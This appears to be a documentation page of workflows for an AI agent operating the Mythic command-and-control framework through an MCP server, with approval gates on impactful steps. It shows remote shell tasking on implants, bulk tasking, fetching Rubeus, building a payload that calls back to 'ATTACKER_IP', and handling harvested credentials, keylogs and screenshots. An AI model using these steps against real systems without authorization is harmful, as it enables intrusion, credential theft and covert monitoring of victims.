# Workflows

Practical, numbered playbooks for operating Mythic v4 through the Mythic MCP Server. Operation access is enforced by the Mythic C2 server's platform permissions, scopes, and API token operation binding. Example values are placeholders (`7`, `42`, `"your-operation"`, `"mtk_your-token"`, UUIDs like `"00000000-0000-0000-0000-000000000000"`).

**Confirmation gates:** Read-only discovery does not require approval, but every impactful action below is marked **[CONFIRM]**. Before running it, state the exact operation, target IDs, action, and expected impact, and obtain explicit operator approval.

## 1. Session preflight, authentication, and operation verification

1. Call `mythic_is_authenticated {}`.
   - `authenticated` / `{"authenticated": true}` means the token or session is valid.
   - `not authenticated` / `{"authenticated": false}` means invalid/expired/revoked credentials, no active password session, or whoami failure. Do not loop.
2. Call `mythic_get_current_user {}` and confirm the returned user and operation details are appropriate for the operator-approved work. This tool reports the authenticated user's Mythic whoami details.
3. Optionally call `mythic_get_operations {}` to see operations visible to the session. Mythic filters rows/fields by permission; non-admin sessions may see only their current operation. Never use it to probe or switch operations.
4. If unauthenticated:
   - **Token mode (`MYTHIC_API_TOKEN` set):** never call `mythic_login`. Ask the operator to verify/rotate the token and restart the server.
   - **Password mode:** call `mythic_login {"username": "your-user", "password": "your-password"}` with operator-provided credentials (never echo them), then repeat steps 1–2. Failed login clears credentials; another explicit login is required only after the operator fixes the cause.
5. If any response contains `permission denied`, `missing_scope`, or an unexpected operation name, stop and report the exact message. Never probe another operation ID or try to switch operations.

## 2. Discover callback and capabilities → issue command → wait → read output → artifacts/MITRE

1. **List callbacks:** `mythic_get_active_callbacks {}` or `mythic_get_all_callbacks {}`. From `items`, record `display_id` (use this as `callback_id`), host, user, OS, and payload type.

   ```json
   { "callback_id": 7 }
   ```

2. **Inspect capabilities:** `mythic_get_loaded_commands {"callback_id": 7}`. Each command includes its `payload_type_name` and `script_only` flag.
3. **Inspect parameter schema:** `mythic_get_command_with_parameters {"payload_type_id": <id from loaded command>, "command_name": "shell"}`.
4. **Select the right task tool:**
   - Agent-side command (`script_only: false`): `mythic_issue_task`.
   - Server-side script-only command (`script_only: true`): `mythic_issue_script_only_task` (see workflow 3).
5. **[CONFIRM] Issue the task:** for example

   ```json
   {
     "callback_id": 7,
     "command": "shell",
     "params": "whoami"
   }
   ```

   `params` is a string: plain string for single/raw commands, JSON object string for multi-parameter commands, `""` for no-parameter commands. Capture the returned task `display_id` (for example `42`).
6. **Wait for completion:** `mythic_wait_for_task {"task_id": 42, "timeout": 60}`. On timeout, poll `mythic_get_task {"task_id": 42}`; timeout does not mean failure.
7. **Read output:** `mythic_get_task_output {"task_id": 42}`. Decode each `response_text` from MIME-linewrapped Base64 before interpreting it (`response_raw` is null). Summarize large output instead of dumping it.
8. **Collect evidence:** `mythic_get_task_artifacts {"task_id": 42}` and `mythic_get_attack_by_task {"task_id": 42}`.
9. **[CONFIRM] Add or adjust mappings:** `mythic_add_mitre_attack_to_task {"task_id": 42, "technique_id": "T1055"}`, tags, or artifacts only if the operator requests it.
10. **[CONFIRM] Reissue (if approved):** `mythic_reissue_task {"task_id": 42}` or `mythic_reissue_task_with_handler {"task_id": 42}` fetch the original task and issue a new identical task (new display ID) via the normal task-issuance path. Treat it as task issuance and confirm with the operator first; read `mythic_get_task_output` instead if you only need the original output.

## 3. Script-only commands, cross-type tasking, bulk tasking, and search/batch

1. **Find script-only commands:** `mythic_get_loaded_commands {"callback_id": 7}` and look for `script_only: true` (for example `forge_collections`, `forge_download`).
2. **[CONFIRM] Issue script-only task:** `mythic_issue_script_only_task` with a loaded script-only command:

   ```json
   {
     "callback_id": 7,
     "command": "forge_collections",
     "params": "{\"collectionName\": \"SharpCollection\", \"commandName\": \"Rubeus\"}"
   }
   ```

   Optional `parameter_group_name` selects a parameter group. Payload type is auto-discovered from loaded commands.
3. **Cross-type tasking:** when a command from a different payload type is loaded on the callback (for example a `forge` command on a `xenon` callback), set `payload_type` explicitly on `mythic_issue_task` or `mythic_issue_task_bulk`:

   ```json
   {
     "callback_id": 7,
     "command": "forge_download",
     "params": "{\"collectionName\": \"SharpCollection\", \"commandName\": \"Rubeus\"}",
     "payload_type": "forge"
   }
   ```

   Verify availability with loaded commands and command schema first.
4. **[CONFIRM] Bulk tasking:** `mythic_issue_task_bulk` accepts 1–50 callback display IDs and runs concurrently:

   ```json
   {
     "callback_ids": [7, 8, 9],
     "command": "ps",
     "params": ""
   }
   ```

   Inspect every per-callback result in `structuredContent.items` (`callback_id`, `success`, `task`, `error`). Partial failures are expected and there is no rollback.
5. **Search tasks:** `mythic_search_tasks` requires at least one filter (`command`, `status`, or `callback_id` display ID). Example:

   ```json
   { "command": "shell", "status": "completed", "callback_id": 7, "limit": 50 }
   ```

   `limit` defaults to 50 and caps at 200; `command` is exact-match.
6. **Batch retrieval:** `mythic_get_tasks_batch {"task_ids": [42, 43, 44]}`. Missing or inaccessible tasks are omitted from `items`; the text summary may list missing IDs. Verify what actually came back.

## 4. Host, process, and network inventory

1. **Hosts:** `mythic_get_hosts {}` (or `{"operation_id": <approved_operation_id>}`; the value is passed to Mythic, which enforces access). Host objects may use operation-specific synthetic IDs.
2. **Host details:** `mythic_get_host_by_id {"host_id": <id returned by mythic_get_hosts>}` or `mythic_get_host_by_hostname {"hostname": "host7"}`.
3. **Callbacks on a host:** `mythic_get_callbacks_for_host {"hostname": "host7"}`.
4. **Network map:** `mythic_get_host_network_map {}`.
5. **Processes:**
   - All operation processes: `mythic_get_processes {}`
   - By callback: `mythic_get_processes_by_callback {"callback_id": 7}` (display ID)
   - Process tree: `mythic_get_process_tree {"callback_id": 7}`
   - By host: `mythic_get_processes_by_host {"host_id": <id from mythic_get_hosts>}`
6. **Related evidence:** `mythic_get_host_artifacts {"host": "host7"}`, `mythic_get_artifacts_by_type {"artifact_type": "ProcessCreate"}`, `mythic_get_keylogs_by_callback {"callback_id": 7}`, `mythic_get_screenshots {"callback_id": 7, "limit": 20}`.

## 5. Payload discovery, build, wait, download, and C2 profile inspection

**Reuse first:** check existing payloads before building anything. Payload builds are costly and impactful.

1. **Documentation first:** `mythic_list_documentation {}`, then `mythic_get_documentation {"path": "c2-profiles/httpx/examples"}` and agent docs (see workflow 7).
2. **Reuse check:** `mythic_get_payloads {}`, `mythic_get_payload {"payload_uuid": "00000000-0000-0000-0000-000000000000"}`, and `mythic_get_payload_on_host {}`. Prefer a compatible existing payload if the operator agrees.
3. **Discover payload types:** `mythic_get_payload_types {}`. Check `supported_c2_profiles` and the payload type ID/name.
4. **Discover build schema:** `mythic_get_payload_type_build_parameters {"payload_type_id": <id>}` and `mythic_get_payload_type_commands {"payload_type_id": <id>}`.
5. **Discover C2 schema:** `mythic_get_c2_profiles {}`, `mythic_get_c2_profile {"profile_id": <id>}`, and `mythic_get_c2_profile_parameters {"c2_profile_id": <id>}`. Check `running` state; the server can inspect global running state but cannot start/stop listeners or fetch container output. Ask the operator to manage global listener lifecycle in Mythic.
6. Inspect C2 indicators/sample message:
   - `mythic_c2_sample_message {"profile_id": <id>}`
   - `mythic_c2_get_ioc {"profile_id": <id>}`
7. **[CONFIRM] Create payload:** `mythic_create_payload` requires `payload_type`. Example:

   ```json
   {
     "payload_type": "xenon",
     "description": "Lab callback",
     "tag": "assessment",
     "c2_profiles": [
       {
         "name": "http",
         "parameters": {
           "callback_host": "http://ATTACKER_IP",
           "callback_port": 80
         }
       }
     ],
     "commands": ["shell", "ps"],
     "build_parameters": {}
   }
   ```

   Optional fields: `filename`, `os`, `selected_os`, `wrapper_payload` (UUID). File-type C2 parameters may be supplied as raw content and auto-uploaded, or as an existing file UUID. Only build after the operator has started the listener and approved the build.
8. **Wait for build:** `mythic_wait_for_payload {"payload_uuid": "<uuid>", "timeout": 120}`. On timeout, poll `mythic_get_payload {"payload_uuid": "<uuid>"}` and check build phase/message.
9. **Inspect payload commands (optional):** `mythic_get_payload_commands {"payload_id": <internal integer id from payload object>}`. Note this tool takes `payload_id`, not UUID.
10. **Download built payload:** `mythic_download_payload {"payload_uuid": "<uuid>"}`. When file vending is enabled (`FILE_VENDING_ENABLED=true`, default), it returns a one-time `download_url` (single-use, default expiry about 5 minutes); when file vending is disabled/unavailable, it falls back to Base64 `payload_data` (with `size_raw`/`size_base64`) in `structuredContent`. Treat URLs as sensitive; do not echo them unnecessarily.
11. **[CONFIRM] Change or remove:** `mythic_rebuild_payload`, `mythic_update_payload`, `mythic_delete_payload`, `mythic_export_payload_config` (UUID-based). C2 instance creation/import and `mythic_c2_host_file` also require confirmation.

## 6. Credentials, artifacts, tags, files, screenshots, and keylogs

### Credentials

- List: `mythic_get_credentials {}`; detail: `mythic_get_credential {"credential_id": <id>}`.
- **[CONFIRM]** `mythic_create_credential {"type": "plaintext", "account": "user", "realm": "DOMAIN", "credential": "<secret>", "comment": "..."}`; `mythic_update_credential`; `mythic_delete_credential {"credential_id": <id>}`.
- Never echo stored credential values in summaries. Report only metadata unless the operator explicitly needs a specific field.

### Artifacts

- List/filter: `mythic_get_artifacts {}`, `mythic_get_artifact {"artifact_id": <id>}`, `mythic_get_host_artifacts {"host": "host7"}`, `mythic_get_artifacts_by_type {"artifact_type": "FileWrite"}`.
- **[CONFIRM]** `mythic_create_artifact {"artifact": "<path-or-IOC>", "base_artifact": "FileWrite", "host": "host7", "task_id": 42}` (task_id is display ID); `mythic_update_artifact {"artifact_id": <id>, "host": "host8"}`; `mythic_delete_artifact {"artifact_id": <id>}` (soft-resolves the artifact).
- Task-generated evidence: `mythic_get_task_artifacts {"task_id": 42}`.

### Tags

- Types: `mythic_get_tag_types {}`, `mythic_get_tag_type {"tag_type_id": <id>}`; **[CONFIRM]** create/update/delete tag types.
- **[CONFIRM]** Apply tag: `mythic_create_tag {"tag_type_id": <id>, "source_type": "callback", "source_id": 7}`. For `source_type` `"task"` and `"callback"`, `source_id` is the display ID; for other types use the object ID.
- Read: `mythic_get_tags {"source_type": "task", "source_id": 42}`, `mythic_get_tag {"tag_id": <id>}`. **[CONFIRM]** `mythic_delete_tag {"tag_id": <id>}`.

### Files

- List: `mythic_get_files {"limit": 100}` and `mythic_get_downloaded_files {"limit": 100}`; metadata: `mythic_get_file {"file_id": "<uuid>"}`; preview: `mythic_preview_file {"file_id": "<uuid>"}`.
- **[CONFIRM] Upload:** `mythic_upload_file {"filename": "notes.txt", "file_data": "<base64>"}`; note the returned `agent_file_id`/UUID.
- Download: `mythic_download_file {"file_uuid": "<uuid>"}` returns a one-time `download_url` when file vending is enabled, falling back to Base64 `file_data` (with `file_uuid`/`size`) when file vending is disabled/unavailable; `mythic_bulk_download_files {"file_uuids": ["<uuid>", "<uuid>"]}` returns a Mythic ZIP `zip_url`. URLs are sensitive.
- **[CONFIRM]** `mythic_delete_file {"file_id": "<uuid>"}`.

### Screenshots

- `mythic_get_screenshots {"callback_id": 7, "limit": 20}` (callback display ID); `mythic_get_screenshot_by_id {"screenshot_id": <id>}`.
- Timeline: `mythic_get_screenshot_timeline {"callback_id": 7, "start_time": "2026-01-01T00:00:00Z", "end_time": "2026-01-02T00:00:00Z"}` (RFC3339).
- Images: `mythic_get_screenshot_thumbnail {"agent_file_id": "<uuid>"}` / `mythic_download_screenshot {"agent_file_id": "<uuid>"}` (one-time URL or base64). **[CONFIRM]** `mythic_delete_screenshot {"agent_file_id": "<uuid>"}`.

### Keylogs

- `mythic_get_keylogs {}` and `mythic_get_keylogs_by_callback {"callback_id": 7}` (display ID). Keylog data can be highly sensitive; summarize and avoid unnecessary disclosure.

## 7. Documentation lookup before payload or C2 work

1. Call `mythic_list_documentation {}` to discover pages for installed agents, C2 profiles, and wrappers. Each entry has a `path`.
2. Call `mythic_get_documentation {"path": "agents/poseidon"}` or another listed path (for example `c2-profiles/httpx/examples`, `agents/poseidon/commands/shell`).
3. Read C2 profile and agent documentation **before** creating payloads; profiles may require configuration files or parameters not obvious from the API.
4. If the documentation server is unreachable, the tool explains that and points to `MYTHIC_DOCS_URL` (default `http://mythic_documentation:8090`). Ask the operator to fix `MYTHIC_DOCS_URL` or the docs container; do not guess configuration.

## 8. API token lifecycle (explicit request; Mythic enforces permissions)

1. Confirm the operator explicitly requested token creation/deletion and the required operation, scopes, owner, and purpose.
2. Check identity/admin status: `mythic_get_current_user {}`. Unauthenticated token creation/deletion permissions (own vs. other operators, operation access) are enforced by Mythic. Operation creation/update/switching is not available through this server; read-only `mythic_get_operations` lists operations Mythic permits the session to see.
3. **[CONFIRM] Create:** `mythic_create_api_token`:

   ```json
   {
     "name": "artex-automation",
     "scopes": ["callback.read", "task.read", "task.write"]
   }
   ```

   - `operation_id` is optional and passed to Mythic, which enforces access; omit it to use Mythic's current/default operation.
   - `operator_id` is optional and passed to Mythic; omit it to default to yourself. Mythic enforces cross-operator permissions.
   - Omit `scopes` only with explicit approval: it defaults to `["*"]` (broad). Prefer least-privilege scopes; Mythic enforces the scope ceiling.
   - `token_type` is deprecated/ignored.
4. **Capture the token value once:** it appears in the text and `structuredContent.token_value` at creation only. Hand it directly to the operator via an approved secure channel, never echo it in chat/logs, and record the returned `token_id` (there is no MCP tool to list API tokens).
5. **Rotation:** create a replacement with the needed scopes, update the server's `MYTHIC_API_TOKEN` and restart the MCP server, confirm `mythic_is_authenticated` + `mythic_get_current_user`, then **[CONFIRM]** delete the old token if its `token_id` is known.
6. **[CONFIRM] Delete:** `mythic_delete_api_token {"token_id": 123}`. Mythic enforces operation and ownership authorization for the deletion.

## 9. Safe manual JSON testing via `local-test/scripts/call_mcp_tool.py`

Use this for local diagnostics, not as a substitute for the MCP client. It calls one tool per invocation and never prints environment secrets.

1. **Preflight over HTTP** (server configured via `local-test/.env` / `docker compose`):

   ```bash
   python3 local-test/scripts/call_mcp_tool.py --tool mythic_is_authenticated
   python3 local-test/scripts/call_mcp_tool.py --tool mythic_get_current_user
   ```

2. **Read-only call with structured output:**

   ```bash
   python3 local-test/scripts/call_mcp_tool.py --tool mythic_get_active_callbacks
   ```

3. **Decode task output:**

   ```bash
   python3 local-test/scripts/call_mcp_tool.py --tool mythic_get_task_output \
     --args '{"task_id": 42}' --decode-response-text
   ```

4. **Arguments from a file or stdin:**

   ```bash
   python3 local-test/scripts/call_mcp_tool.py --tool mythic_get_task_output \
     --args-file task.json --decode-response-text
   echo '{"task_id": 42}' | python3 local-test/scripts/call_mcp_tool.py \
     --tool mythic_get_task_output --args-file - --decode-response-text
   ```

5. **Full MCP result for debugging:**

   ```bash
   python3 local-test/scripts/call_mcp_tool.py --tool mythic_get_all_callbacks --full-result
   ```

6. **stdio mode** (from repo root or with `--command` pointing at a built binary; exported env is inherited):

   ```bash
   export MYTHIC_URL=https://mythic.lab:7443
   export MYTHIC_API_TOKEN=mtk_your-token
   python3 local-test/scripts/call_mcp_tool.py --transport stdio \
     --command "go run ./cmd/mythic-mcp" \
     --tool mythic_is_authenticated
   ```

7. **Apply confirmation gates.** The helper does not bypass safety rules: do not use it to issue tasks, delete data, create tokens, probe other operations, or test destructive actions without explicit operator approval. Put secrets only in server environment, never in `--args`/`--args-file`.

See [Conventions](conventions.md) for flags/defaults and [Troubleshooting](troubleshooting.md) for helper and server errors.
